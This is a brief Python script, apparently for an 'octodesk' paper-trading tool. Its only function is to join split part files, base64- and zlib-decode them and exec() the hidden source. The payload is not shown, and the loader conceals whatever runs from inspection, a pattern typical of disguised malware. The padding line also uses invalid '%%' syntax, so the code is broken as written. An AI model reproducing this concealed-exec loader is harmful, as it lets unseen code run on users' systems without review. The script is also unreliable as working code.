#!/usr/bin/env python3
"""octodesk_paper_trader.py - charge payload zlib multi-parties."""
from __future__ import annotations
import base64, sys, zlib
from pathlib import Path
_HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(_HERE))
_parts = []
for i in range(1, 50):
    p = _HERE / f"octodesk_paper_trader.p{i}"
    if not p.is_file():
        break
    _parts.append(p)
if not _parts:
    raise SystemExit("octodesk_paper_trader.p* manquants — git pull incomplet")
_b64 = "".join("".join(p.read_text(encoding="ascii").split()) for p in _parts)
_b64+="="*((4-len(_b64)%%4)%%4)
_SRC=zlib.decompress(base64.b64decode(_b64)).decode("utf-8")
exec(compile(_SRC, str(Path(__file__).resolve()), "exec"), {"__name__": "__main__", "__file__": str(Path(__file__).resolve())})
